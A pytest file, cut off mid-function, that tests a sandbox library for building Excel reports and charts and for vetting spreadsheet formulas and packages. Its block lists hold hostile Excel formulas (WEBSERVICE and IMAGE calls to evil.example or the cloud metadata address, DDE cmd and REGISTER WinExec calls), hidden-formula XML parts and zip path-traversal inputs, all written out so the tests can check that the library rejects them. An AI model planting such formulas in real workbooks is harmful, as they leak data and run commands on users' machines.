"""Tests for the pre-installed sandbox `conclave_helpers` library."""

from __future__ import annotations

import math
import os
from pathlib import Path

import openpyxl
import pytest
from sandbox_mcp.sandbox_helpers import (
    cells,
    charts,
    column_meaning,
    csv_files,
    excel_report,
    number_text,
    tables,
    waterfall,
)


def test_excel_report_builds_styled_workbook_with_formulas_and_injection_guard(tmp_path: Path) -> None:
    out = tmp_path / "model.xlsx"
    rep = excel_report.ExcelReport("Q4 Credit Summary", subtitle="Test Book")
    ws = rep.add_sheet("Summary")
    rep.add_kpis(ws, [("Total Debt", 420.5, "$M"), ("Leverage", 4.1, "x")])
    hdr, end = rep.add_table(
        ws,
        [
            {"Facility": "Term Loan B", "Current": 300.0, "Stress": 325.0, "Variance": None},
            {"Facility": '=HYPERLINK("http://evil")', "Current": 120.5, "Stress": 135.0, "Variance": None},
        ],
        formats={"Current": "$M", "Stress": "$M", "Variance": "$M"},
        formulas={"Variance": "=C{r}-B{r}"},
        total_row=True,
    )
    rep.add_note(ws, "Source: credit_agreement.pdf")
    rep.save(str(out))

    assert out.is_file()
    wb = openpyxl.load_workbook(out, data_only=False)
    s = wb["Summary"]
    assert s.views.sheetView[0].showGridLines is False
    bad_cell = s.cell(row=hdr + 2, column=1)
    assert bad_cell.data_type == "s"
    assert bad_cell.quotePrefix is True
    assert bad_cell.value == '=HYPERLINK("http://evil")'
    assert s.cell(row=hdr + 1, column=4).value == f"=C{hdr + 1}-B{hdr + 1}"
    assert s.cell(row=end, column=1).value == "Total"
    assert s.cell(row=end, column=2).value == f"=SUM(B{hdr + 1}:B{end - 1})"
    assert s.cell(row=end, column=4).value == f"=SUM(D{hdr + 1}:D{end - 1})"


def test_excel_report_total_row_sums_products_and_recomputes_ratios(tmp_path: Path) -> None:
    """H1 regression: multiplicative formula column (=B{r}*C{r}) must SUM on total row, while % ratio recomputes."""
    out = tmp_path / "totals.xlsx"
    rep = excel_report.ExcelReport("Book")
    ws = rep.add_sheet("P/L")
    assert rep._ws("P/L") is ws
    hdr, end = rep.add_table(
        ws,
        {"Item": ["A", "B"], "Qty": [10, 20], "Price": [5, 7], "MV": [None, None], "Share": [None, None]},
        formats={"Qty": "int", "Price": "$2", "MV": "$0", "Share": "%"},
        formulas={"MV": "=B{r}*C{r}", "Share": "=D{r}/190"},
        total_row=True,
    )
    rep.save(str(out))
    wb = openpyxl.load_workbook(out, data_only=False)
    assert wb.sheetnames == ["P L"]
    s = wb["P L"]
    assert s.cell(row=end, column=4).value == f"=SUM(D{hdr + 1}:D{end - 1})"
    assert s.cell(row=end, column=5).value == f"=D{end}/190"


def test_excel_report_handles_clean_dash_plus_na_datetime64_period_ctrl_and_groupby_index(
    tmp_path: Path,
) -> None:
    from datetime import UTC, datetime

    import numpy as np
    import pandas as pd

    out = tmp_path / "edge_types.xlsx"
    rep = excel_report.ExcelReport("Edge Types")
    ws = rep.add_sheet("Data")
    hdr, _ = rep.add_table(
        ws,
        [
            {
                "Note": "-\x00\x0bclean",
                "Delta": "+5.2% vs plan",
                "Missing": pd.NA,
                "When": datetime(2026, 12, 25, 12, 0, tzinfo=UTC),
                "NpDate": np.datetime64("2026-12-26T00:00:00", "ns"),
                "Quarter": pd.Period("2026Q4", freq="Q"),
                "Tags": ["a", "b"],
            },
        ],
    )
    gdf = pd.DataFrame({"Sector": ["Tech", "Health"], "Rev": [100, 200]}).groupby("Sector").sum()
    ghdr, gend = rep.add_table(ws, gdf, formulas={"Prev": "=B{r-1}"})
    rep.save(str(out))
    wb = openpyxl.load_workbook(out, data_only=False)
    s = wb["Data"]
    assert s.cell(row=hdr + 1, column=1).value == "-clean"
    assert s.cell(row=hdr + 1, column=2).value == "+5.2% vs plan"
    assert s.cell(row=hdr + 1, column=3).value is None
    assert s.cell(row=hdr + 1, column=4).value == datetime(2026, 12, 25, 12, 0)
    assert s.cell(row=hdr + 1, column=5).value == datetime(2026, 12, 26, 0, 0)
    assert s.cell(row=hdr + 1, column=6).value == "2026Q4"
    assert s.cell(row=hdr + 1, column=7).value == '["a", "b"]'
    assert s.cell(row=ghdr, column=1).value == "Sector"
    assert s.cell(row=gend, column=1).value in ("Health", "Tech")


def test_formula_wrapper_rejects_unsafe_and_allows_quoted_display_text() -> None:
    assert cells.Formula("SUM(A1:A5)").expr == "=SUM(A1:A5)"
    assert cells.Formula('=IF(A1>0,"Margin call (est.)","")').expr == '=IF(A1>0,"Margin call (est.)","")'
    assert cells.Formula("='Margin Call (Q4)'!B2").expr == "='Margin Call (Q4)'!B2"
    assert cells.Formula("='A|B'!A1").expr == "='A|B'!A1"
    assert cells.Formula("=SUM(Table1[Amount])").expr == "=SUM(Table1[Amount])"
    for bad in (
        '=WEBSERVICE("http://169.254.169.254")',
        "='a\"b'!A1&WEBSERVICE(\"http://evil.example/\"&A1)&'c\"d'!A1",
        "=cmd|' /C calc'!A0",
        "=cmd|'/C calc\n'!A0",
        '=DDE("cmd","/C calc","!")',
        '=IMAGE("http://evil.example/leak?x="&A1)',
        "='[secret.xlsx]Sheet1'!A1",
        "='C:\\x\\book.xlsx'!Name",
        '=CUBEVALUE("conn","[Measures].[x]")',
        '=STOCKHISTORY("AAPL",DATE(2026,1,1))',
    ):
        with pytest.raises(ValueError, match="Unsafe Excel formula"):
            cells.Formula(bad)


def test_pct_and_currency_formatting_is_consistent() -> None:
    assert number_text._fmt_num(0.1, "%") == "10.0%"
    assert number_text._fmt_num(1.8, "%") == "180.0%"
    assert number_text._fmt_num(1.2, "%pts") == "1.2%"
    assert number_text._fmt_num(1.2, "%", pct_fraction=False) == "1.2%"
    assert number_text._fmt_num(-150.0, "$M") == "-$150.0M"
    assert number_text._fmt_num(-12.5, "$2") == "-$12.50"


def test_write_excel_and_inspect_files_roundtrip(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    xlsx = tmp_path / "book.xlsx"
    excel_report.write_excel(
        str(xlsx),
        {
            "Positions": {
                "data": [{"Name": "Northwind", "Debt": 185.0}, {"Name": "Meridian", "Debt": 95.0}],
                "formats": {"Debt": "$M"},
                "total_row": True,
            }
        },
        title="Book",
    )
    res = csv_files.inspect_files(str(xlsx))
    captured = capsys.readouterr().out
    assert str(xlsx) in res
    assert "Positions" in captured
    assert "Northwind" in captured
    dup_csv = tmp_path / "dup.csv"
    dup_csv.write_text("A, A\n1,2\n", encoding="utf-8")
    dup_res = csv_files.inspect_files(str(dup_csv))
    assert dup_res[str(dup_csv)]["cols"] == ["A", "A_2"]


def test_chart_helpers_render_pngs(tmp_path: Path) -> None:
    bar_path = tmp_path / "bar.png"
    line_path = tmp_path / "line.png"
    wf_path = tmp_path / "wf.png"
    charts.save_bar(
        str(bar_path),
        ["Q1", "Q2", "Q3"],
        {"Rev": [100, 112, 125]},
        title="Debt ($M) vs EBITDA ($M)",
        fmt="$M",
    )
    charts.save_line(
        str(line_path), ["Q1", "Q2", "Q3"], {"Margin": [0.18, 0.19, 0.21]}, title="Margin", fmt="%"
    )
    waterfall.save_waterfall(
        str(wf_path),
        ["Start", "Add-on", "EBITDA", "End"],
        [3.5, 0.9, -0.3, 4.1],
        totals=[0, -1],
        title="Leverage Bridge",
        fmt="x",
    )
    for p in (bar_path, line_path, wf_path):
        assert p.is_file() and os.path.getsize(p) > 2000
    rep = excel_report.ExcelReport("Charts")
    ws = rep.add_sheet("ChartSheet")
    before = rep._cursors[ws.title]
    rep.add_chart_image(ws, str(bar_path))
    assert rep._cursors[ws.title] > before


def test_recheck_regressions_sorted_df_totals_column_dicts_types_and_sheets(tmp_path: Path) -> None:
    """Opus 5.6 re-check regressions: H-A, M-C, M-D, M-E, M-F, Low 1-5."""
    from decimal import Decimal
    from enum import Enum
    from uuid import uuid4

    import numpy as np
    import pandas as pd

    class _Tier(Enum):
        SENIOR = "senior"

    df = pd.DataFrame(
        {
            "Name": ["B", "A", "C"],
            "Debt": [200.0, 100.0, 300.0],
            "Eb": [50.0, 25.0, 60.0],
            "Lev": [None, None, None],
        }
    )
    sorted_df = df.sort_values("Debt")
    filtered_df = df[df["Debt"] >= 200.0]
    drop_false_df = df.set_index("Name", drop=False)

    out = tmp_path / "recheck.xlsx"
    rep = excel_report.ExcelReport("Recheck")
    rep.add_table(
        "Sheet",
        sorted_df,
        formats={"Debt": "$M", "Eb": "$M", "Lev": "x"},
        formulas={"Lev": "=B{r}/C{r}"},
        total_row=True,
    )
    ws_next = rep.add_sheet("Summary")
    assert rep._ws("summary") is ws_next
    assert "Sheet" in rep.wb.sheetnames and "Summary" in rep.wb.sheetnames
    assert [rep.wb["Sheet"].cell(row=1, column=c).value for c in range(1, 5)] == ["Name", "Debt", "Eb", "Lev"]
    assert rep.wb["Sheet"].cell(row=2, column=4).value == "=B2/C2"

    cols_filt, _ = tables._tabularize(filtered_df)
    assert cols_filt == ["Name", "Debt", "Eb", "Lev"]
    cols_df, _ = tables._tabularize(drop_false_df)
    assert cols_df == ["Name", "Debt", "Eb", "Lev"]

    hdr_mc, end_mc = rep.add_table(
        ws_next,
        [
            {
                "Item": "Y1",
                "Rev": Decimal("100.0"),
                "RawPct": 0.60,
                "Pct2": 0.65,
                "Growth": None,
                "Spread": None,
            },
            {
                "Item": "Y2",
                "Rev": Decimal("110.0"),
                "RawPct": 0.70,
                "Pct2": 0.72,
                "Growth": None,
                "Spread": None,
            },
        ],
        formats={
            "Rev": "$M",
            "RawPct": "0.0%",
            "Pct2": "0.0%",
            "Growth": "%",
            "Spread": "bps",
            "Pts": "%pts",
        },
        formulas={"Growth": "=B{r}/B{r-1}-1", "Spread": "=(D{r}-C{r})*10000"},
        total_row=True,
    )
    assert ws_next.cell(row=end_mc, column=2).value == f"=SUM(B{hdr_mc + 1}:B{end_mc - 1})"
    assert ws_next.cell(row=end_mc, column=3).value is None
    assert ws_next.cell(row=end_mc, column=5).value is None
    assert ws_next.cell(row=end_mc, column=6).value is None

    hdr_sub, end_sub = rep.add_table(
        ws_next,
        {"Item": ["X", "Y"], "A": [10, 20], "B": [5, 5], "Ratio": [None, None]},
        formats={"Ratio": "%"},
        formulas={"Ratio": "=B{r}/C{r}"},
        total_row=["A"],
    )
    assert ws_next.cell(row=end_sub, column=2).value == f"=SUM(B{hdr_sub + 1}:B{end_sub - 1})"
    assert ws_next.cell(row=end_sub, column=3).value is None
    assert ws_next.cell(row=end_sub, column=4).value is None

    c_cols, c_rows = tables._tabularize(
        {2023: range(2), 2024: pd.Series([10, 20]), "Arr": np.array([1.5, 2.5])}
    )
    assert c_cols == ["2023", "2024", "Arr"]
    assert c_rows == [[0, 10, 1.5], [1, 20, 2.5]]

    rep.add_table(
        ws_next,
        [
            {
                "Iv": pd.Interval(0, 10),
                "Id": uuid4(),
                "Tier": _Tier.SENIOR,
                "Fs": frozenset({"a"}),
                "TupDict": {(1, 2): "x"},
                "BadStr": "ok\ud800\ufffe!",
            }
        ],
    )
    rep.save(str(out))
    assert out.is_file()

    assert number_text._fmt_num(0.18254, "%2") == "18.25%"
    assert number_text._fmt_num(1234.567, "dec") == "1,234.57"
    assert number_text._fmt_num(1234.567, "dec1") == "1,234.6"
    assert cells._excel_fmt("%pts") == '0.0"%"'
    assert cells._excel_fmt("%pts0") == '0"%"'

    assert cells._dedupe_columns(["A", "A", "A_2"]) == ["A", "A_2", "A_2_2"]

    tsv = tmp_path / "d.tsv"
    tsv.write_text("X\tY\n1\t2\n", encoding="utf-8")
    assert list(csv_files.load_table(str(tsv), sep="\t").columns) == ["X", "Y"]
    assert not csv_files.load_table(str(out), sheet=None).empty
    assert not csv_files.load_table(str(out), sheet_name="Sheet").empty

    neg_wf = tmp_path / "neg_wf.png"
    waterfall.save_waterfall(
        str(neg_wf), ["Start", "Loss", "End"], [10.0, -60.0, -50.0], totals=[0, -1], fmt="$M"
    )
    assert neg_wf.is_file() and os.path.getsize(neg_wf) > 2000


def test_recheck_formula_security_and_finance_parity() -> None:
    """Opus 5.6 re-check H-B, H-C, M-A, M-B: XML comment/extension/docProps audit bypasses blocked,
    _xlfn./_xll./quote-desync blocked, and real finance formulas + structured refs allowed."""
    import io
    import zipfile

    from sandbox_mcp.office.audit import xlsx_parts
    from sandbox_mcp.office.formulas import safety
    from sandbox_mcp.office.zip_files import parts

    for bad in (
        '=_xlfn.WEBSERVICE("http://169.254.169.254")',
        '=_xlfn.IMAGE("http://evil/x")',
        '=_xlfn.STOCKHISTORY("AAPL",DATE(2026,1,1))',
        "=_xlfn.ENCODEURL(A1)",
        '=_xlfn.FILTERXML("<a/>","//a")',
        '=EVALUATE("1+1")',
        '=REGISTER("kernel32","WinExec","JJ","x")',
        "=_xll.foo(A1)",
        '=PY("1+1")',
        "='//evil/x'!A1",
        "=Table1['#]&WEBSERVICE(A1)&Table1['#]",
    ):
        with pytest.raises(ValueError, match="Unsafe Excel formula"):
            cells.Formula(bad)
        assert not safety.is_safe_excel_formula(bad), f"office allowed unsafe: {bad}"

    for good in (
        "=SUM(Table1[Amount])+Sheet2!B1",
        "=[@Price]*Rates!B1",
        "=Table1[[Debt/EBITDA]]",
        "=YEARFRAC(A1,B1,1)",
        "=IPMT(0.05/12,1,60,100000)+PPMT(0.05/12,1,60,100000)",
        "=MIRR(A1:A5,0.08,0.05)",
        "=SUBTOTAL(9,B2:B10)",
        "=MOD(ROW(),2)=0",
        "=IF(ISNA(A1),NOW(),PRICE(A1,B1,0.05,0.06,100,2))",
        "=CORREL(A1:A10,B1:B10)+SLOPE(A1:A10,B1:B10)+_xlfn.NORM.S.DIST(1.5,TRUE)",
        "=INDEX(A1:C3,,2)",
        "=IF(A1>0,B1,)",
        "=SUM({1,2;3,4})",
        "=Übersicht!A2",
        "=_xlfn.FILTER(A1:B10,B1:B10>0)",
        "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)",
    ):
        assert cells.Formula(good).expr == good
        assert safety.is_safe_excel_formula(good), (
            f"office blocked valid finance formula: {good} ({safety.explain_unsafe_excel_formula(good)})"
        )

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>A2<!-- -->&amp;_xlfn.WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    for part_name in (
        "xl/worksheets/sheet1.xml",
        "xl/worksheets/sheet1.dat",
        "xl/worksheets/sheet1.XML",
        "docProps/sheet1.xml",
    ):
        viols = xlsx_parts._audit_xlsx_xml_formulas({part_name: evil_sheet})
        assert viols, f"XML audit missed {part_name}"
        assert viols[0].get("cell") == "A1"
        assert "WEBSERVICE" in (viols[0].get("reason") or "")

    wb_xml = f'<workbook xmlns="{ns}"><definedNames><definedName name="TotalDebt">Sheet1!$B$2</definedName><definedName name="Cash">Sheet1!$B$3</definedName><definedName name="NetDebt">TotalDebt-Cash</definedName></definedNames></workbook>'.encode()
    assert xlsx_parts._audit_xlsx_xml_formulas({"xl/workbook.xml": wb_xml}) == []

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        )
        zf.writestr("xl/worksheets/sheet1.dat", evil_sheet)
    assert xlsx_parts._audit_xlsx_xml_formulas(parts._read_zip_parts(buf.getvalue()))


def test_final_recheck_regressions_binary_parts_large_export_rels_dates_and_formulas(tmp_path: Path) -> None:
    """Opus 5.6 final re-check regressions: H1 (printerSettings/.odttf), H2 (20k rows), H3 (.rels worksheet +
    unreadable PK fail-closed), M1 (datetime64/timedelta64 arrays), M2 (MultiIndex drop=False), M3 (column ranges),
    M4 (_xlfn._xlws./#N/A/INDEX:INDEX/5k chars), M5 (raw 0.0x + cross-sheet ref), and Lows."""
    import io
    import zipfile
    from datetime import datetime

    import pandas as pd
    from sandbox_mcp.office.audit import xlsx_parts
    from sandbox_mcp.office.formulas import safety, tokens
    from sandbox_mcp.office.sanitizing import parts as office_parts
    from sandbox_mcp.office.zip_files import parts

    ct_bin = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.printerSettings"/>'
        b'<Default Extension="odttf" ContentType="application/vnd.openxmlformats-officedocument.obfuscatedFont"/>'
        b'<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
        b"</Types>"
    )
    ok_sheet = b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>SUM(B1:B5)</f></c></row></sheetData></worksheet>'
    assert (
        xlsx_parts._audit_xlsx_xml_formulas(
            {
                "[Content_Types].xml": ct_bin,
                "xl/printerSettings/printerSettings1.bin": b"\x00\x01\x02\xffbinary-printer-blob",
                "word/fonts/font1.odttf": b"\x00\xfe\xed\xfabinary-font",
                "xl/worksheets/sheet1.xml": ok_sheet,
            }
        )
        == []
    )

    big_path = tmp_path / "big20k.xlsx"
    big_df = pd.DataFrame({"A": range(20_000), "B": [1.5] * 20_000, "C": [2.5] * 20_000, "D": [3.5] * 20_000})
    excel_report.write_excel(str(big_path), {"Big": big_df})
    big_bytes = big_path.read_bytes()
    big_parts = parts._read_zip_parts(
        big_bytes,
        max_input_bytes=100_000_000,
        max_entries=10_000,
        max_entry_bytes=150_000_000,
        max_total_bytes=250_000_000,
        max_ratio=1_000,
    )
    assert xlsx_parts._audit_xlsx_xml_formulas(big_parts) == []

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("https://evil.example/"&amp;A2)</f></c></row></sheetData></worksheet>'.encode()
    assert xlsx_parts._audit_xlsx_xml_formulas({"xl/s.rels": evil_sheet})
    ext_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="https://evil.example/x.xlsx" TargetMode="External"/>'
        b"</Relationships>"
    )
    assert office_parts._sanitize_ooxml_parts({"xl/_rels/workbook.xml.RELS": ext_rels})
    trav_buf = io.BytesIO()
    with zipfile.ZipFile(trav_buf, "w") as zf:
        zf.writestr("../evil.txt", "boom")
    with pytest.raises(ValueError, match="unsafe path"):
        parts._read_zip_parts(trav_buf.getvalue(), max_input_bytes=100_000_000)

    d_df = pd.DataFrame(
        {"d": pd.to_datetime(["2026-01-01", "2026-02-01"]), "td": pd.to_timedelta(["1 days", "2 days"])}
    )
    rep = excel_report.ExcelReport("Types")
    ws = rep.add_sheet("T\x00\x0b1")
    hdr, _ = rep.add_table(ws, {"d": d_df["d"].values, "td": d_df["td"].values})
    assert ws.cell(row=hdr + 1, column=1).value == datetime(2026, 1, 1, 0, 0)
    assert isinstance(ws.cell(row=hdr + 1, column=2).value, str)

    mi_df = pd.DataFrame(
        {"Fund": ["F1", "F2"], "Name": ["A", "B"], "Debt": [30.0, 60.0], "Eb": [10.0, 20.0]}
    ).set_index(["Fund", "Name"], drop=False)
    mi_cols, _ = tables._tabularize(mi_df)
    assert mi_cols == ["Fund", "Name", "Debt", "Eb"]

    long_expr = "=" + "+".join(["A1"] * 1_600)
    assert len(long_expr) > 4_000
    for good in (
        "=SUM(Table1[[Q1]:[Q4]])",
        "=SUM(Table1[])",
        "=_xlfn._xlws.FILTER(A1:B10,B1:B10>0)",
        "=_xlfn._xlws.SORT(A1:B10,1,1)",
        "=IF(ISODD(ROW()),RAND(),RANDBETWEEN(1,10))",
        "=IF(TRUE(),#N/A,LINEST(B1:B5,A1:A5))",
        "=SUM(INDEX(A1:B5,1,1):INDEX(A1:B5,5,2))",
        "=NETWORKDAYS.INTL(A1,B1,1)",
        long_expr,
    ):
        assert cells.Formula(good).expr == good
        assert safety.is_safe_excel_formula(good), (
            f"blocked: {good[:60]} ({safety.explain_unsafe_excel_formula(good)})"
        )
    assert safety.is_safe_excel_formula("Sheet1!#REF!", require_leading_equals=False)
    assert tokens._normalize_xlfn_formula("=FILTER(A1:A5,A1:A5>0)") == "=_xlfn._xlws.FILTER(A1:A5,A1:A5>0)"
    assert tokens._normalize_xlfn_formula("=NETWORKDAYS.INTL(A1,B1,1)") == "=NETWORKDAYS.INTL(A1,B1,1)"

    hdr_m5, end_m5 = rep.add_table(
        ws,
        [
            {"Item": "A", "Val": 10.0, "Mult": 3.0, "Scaled": None},
            {"Item": "B", "Val": 20.0, "Mult": 2.0, "Scaled": None},
        ],
        formats={"Mult": "0.0x", "Scaled": "%"},
        formulas={"Scaled": "=B{r}/Rates!C{r}"},
        total_row=True,
    )
    assert ws.cell(row=end_m5, column=2).value == f"=SUM(B{hdr_m5 + 1}:B{end_m5 - 1})"
    assert ws.cell(row=end_m5, column=3).value is None
    assert ws.cell(row=end_m5, column=4).value is None

    vc_cols, vc_rows = tables._tabularize(pd.Series(["a", "b", "a"]).value_counts())
    assert len(vc_cols) == 2 and len(vc_rows) == 2
    circ: dict[str, object] = {}
    circ["self"] = circ
    assert isinstance(cells._safe_cell_value(circ), str)


def test_v3_audit_regressions_export_limits_csv_prefix_xlsb_xlfn_sheetnames_and_pptx_charts(tmp_path):
    """Opus 5.6 v3 regressions: H-1 outer scan limits aligned with export audit, M-1 PK-prefixed CSV allowed,
    M-2 prefixed ZIP blocked, M-3 .xlsb binary parts not forced to XML, M-4 ExcelReport _xlfn. normalization,
    M-5 31-char deduplicated sheet names, M-6 PPTX native chart .xlsx embedding allowed when clean & blocked when evil,
    and Lows (timedelta64 format, duplicate ZIP entries, URL-encoded/BOM-less UTF-16BE parts, spill B2#, quoted 3-D
    ranges, extra safe Excel functions, 0.0\\x / 0.0 x ratios, nested workbook in zip)."""
    import io
    import random
    import zipfile

    import pandas as pd
    from sandbox_mcp.export_checks.file_kinds import _is_zip_bytes
    from sandbox_mcp.export_checks.payload_scan import _scan_payload
    from sandbox_mcp.office.audit import xlsx_parts
    from sandbox_mcp.office.formulas import safety
    from sandbox_mcp.office.sanitizing import parts as office_parts
    from sandbox_mcp.office.zip_files import parts

    rng = random.Random(42)
    big_path = tmp_path / "rand18k.xlsx"
    big_df = pd.DataFrame({f"C{i}": [rng.random() for _ in range(18_000)] for i in range(12)})
    excel_report.write_excel(str(big_path), {"Data": big_df})
    big_bytes = big_path.read_bytes()
    with zipfile.ZipFile(io.BytesIO(big_bytes)) as zf:
        max_entry = max(i.file_size for i in zf.infolist())
    assert max_entry > 10_000_000, f"expected >10MB entry, got {max_entry}"
    assert (
        _scan_payload(
            big_bytes,
            max_entries=10_000,
            max_entry_bytes=150_000_000,
            max_total_bytes=250_000_000,
            max_ratio=1_000,
        )
        is None
    )

    assert not _is_zip_bytes(b"PKR,USD\n1,2\n")
    assert _scan_payload(b"PKR,USD\n1,2\n") is None

    good_buf = io.BytesIO()
    with zipfile.ZipFile(good_buf, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
    prefixed = b"\x00" + good_buf.getvalue()
    assert _is_zip_bytes(prefixed)
    with pytest.raises(ValueError, match="corrupt or unreadable"):
        parts._read_zip_parts(prefixed, max_input_bytes=100_000_000)

    xlsb_ct = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        b'<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.printerSettings"/>'
        b'<Override PartName="/xl/workbook.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
        b'<Override PartName="/xl/worksheets/sheet1.bin" ContentType="application/vnd.ms-excel.worksheet"/>'
        b"</Types>"
    )
    xlsb_root_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.bin"/>'
        b"</Relationships>"
    )
    xlsb_wb_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.bin"/>'
        b"</Relationships>"
    )
    xlsb_parts = {
        "[Content_Types].xml": xlsb_ct,
        "_rels/.rels": xlsb_root_rels,
        "xl/_rels/workbook.bin.rels": xlsb_wb_rels,
        "xl/workbook.bin": b"\x83\x00\x01\x02biff12-wb",
        "xl/worksheets/sheet1.bin": b"\x81\x00\x03\x04biff12-sheet",
    }
    assert office_parts._sanitize_ooxml_parts(dict(xlsb_parts)) == []
    assert xlsx_parts._audit_xlsx_xml_formulas(xlsb_parts) != []
    assert xlsx_parts._audit_xlsx_xml_formulas(xlsb_parts, allow_binary_spreadsheet_parts=True) == []

    assert cells.Formula("=XLOOKUP(A2,A:A,B:B)").expr == "=_xlfn.XLOOKUP(A2,A:A,B:B)"
    assert cells.Formula("=STDEV.S(B2:B10)").expr == "=_xlfn.STDEV.S(B2:B10)"
    assert cells.Formula("=FILTER(A2:B10,B2:B10>0)").expr == "=_xlfn._xlws.FILTER(A2:B10,B2:B10>0)"
    assert cells.Formula("=SUM(B2:B10)").expr == "=SUM(B2:B10)"

    rep = excel_report.ExcelReport("Funds")
    ws1 = rep.add_sheet("Northwind Credit Opportunities Fund II LP - Class A")
    ws2 = rep.add_sheet("Northwind Credit Opportunities Fund II LP - Class B")
    ws3 = rep.add_sheet("Northwind Credit Opportunities Fund II LP - Class C")
    assert all(len(s) <= 31 for s in rep.wb.sheetnames), rep.wb.sheetnames
    assert len({s.lower() for s in rep.wb.sheetnames}) == 3
    assert ws1.title != ws2.title != ws3.title

    chart_xlsx_path = tmp_path / "chart_embed.xlsx"
    excel_report.write_excel(str(chart_xlsx_path), {"Chart": [{"Cat": "A", "Val": 10}]})
    pptx_chart_rels = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="../embeddings/Microsoft_Excel_Sheet1.xlsx"/>'
        b"</Relationships>"
    )
    pptx_parts = {
        "[Content_Types].xml": b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>',
        "ppt/presentation.xml": b"<p:presentation xmlns:p='http://schemas.openxmlformats.org/presentationml/2006/main'/>",
        "ppt/charts/_rels/chart1.xml.rels": pptx_chart_rels,
        "ppt/embeddings/Microsoft_Excel_Sheet1.xlsx": chart_xlsx_path.read_bytes(),
    }
    assert office_parts._sanitize_ooxml_parts(dict(pptx_parts), allow_chart_xlsx_embeddings=True) == []
    pptx_ole = dict(pptx_parts)
    pptx_ole["ppt/embeddings/oleObject1.bin"] = b"OLE"
    assert office_parts._sanitize_ooxml_parts(pptx_ole, allow_chart_xlsx_embeddings=True)

    td_s = pd.to_timedelta(["1 days", "2 days"])
    assert cells._safe_cell_value(td_s.values[0]) == "1 days 00:00:00"
    assert column_meaning._is_ratio_format(r"0.0\x")
    assert column_meaning._is_ratio_format("0.0 x")

    dup_buf = io.BytesIO()
    with zipfile.ZipFile(dup_buf, "w") as zf:
        zf.writestr("xl/worksheets/sheet1.xml", "evil")
        zf.writestr("xl/worksheets/sheet1.xml", "clean")
    with pytest.raises(ValueError, match="duplicate entry"):
        parts._read_zip_parts(dup_buf.getvalue(), max_input_bytes=100_000_000)

    utf16be_evil = '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil.example")</f></c></row></sheetData></worksheet>'.encode(
        "utf-16-be"
    )
    enc_ct = (
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Override PartName="/xl/s%31.dat" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
        b"</Types>"
    )
    assert xlsx_parts._audit_xlsx_xml_formulas({"[Content_Types].xml": enc_ct, "xl/s1.dat": utf16be_evil})

    for good_low in (
        "=SUM(B2#)",
        "=_xlfn.ANCHORARRAY(B2)",
        "=_xlfn.SINGLE(B2:B5)",
        "=_xlfn.AGGREGATE(9,6,A1:A10)",
        "=ISO.CEILING(A1,5)",
        "=SUM('Q1 X:Q4 X'!B2)",
        '=ERF(0.5)+PEARSON(A1:A5,B1:B5)+CONVERT(10,"m","ft")',
        "=CONFIDENCE.NORM(0.05,1.2,100)+COUPDAYSNC(A1,B1,2,0)",
        '=ADDRESS(1,1)+GETPIVOTDATA("Sales",A1)',
    ):
        assert safety.is_safe_excel_formula(good_low), (
            f"blocked: {good_low} ({safety.explain_unsafe_excel_formula(good_low)})"
        )


def test_v4_audit_sheet_aliases_dynamic_arrays_ratios_and_validator(tmp_path: Path) -> None:
    """Opus 5.6 v4 regressions: M-2 colliding sheet _ws alias map, M-3 dynamic arrays (B2# -> ANCHORARRAY,
    LET -> _xlpm., FILTER/SORT -> ArrayFormula + cm='1' + xl/metadata.xml), ISO.CEILING / AGGREGATE,
    0.0\" x\" / 0.0\\ \\x ratio formats, and rejecting B2##."""
    import zipfile

    from sandbox_mcp.office.audit import archives
    from sandbox_mcp.office.formulas import safety, tokens

    rep = excel_report.ExcelReport("Funds")
    name_a = "Northwind Credit Opportunities Fund II LP - Class A"
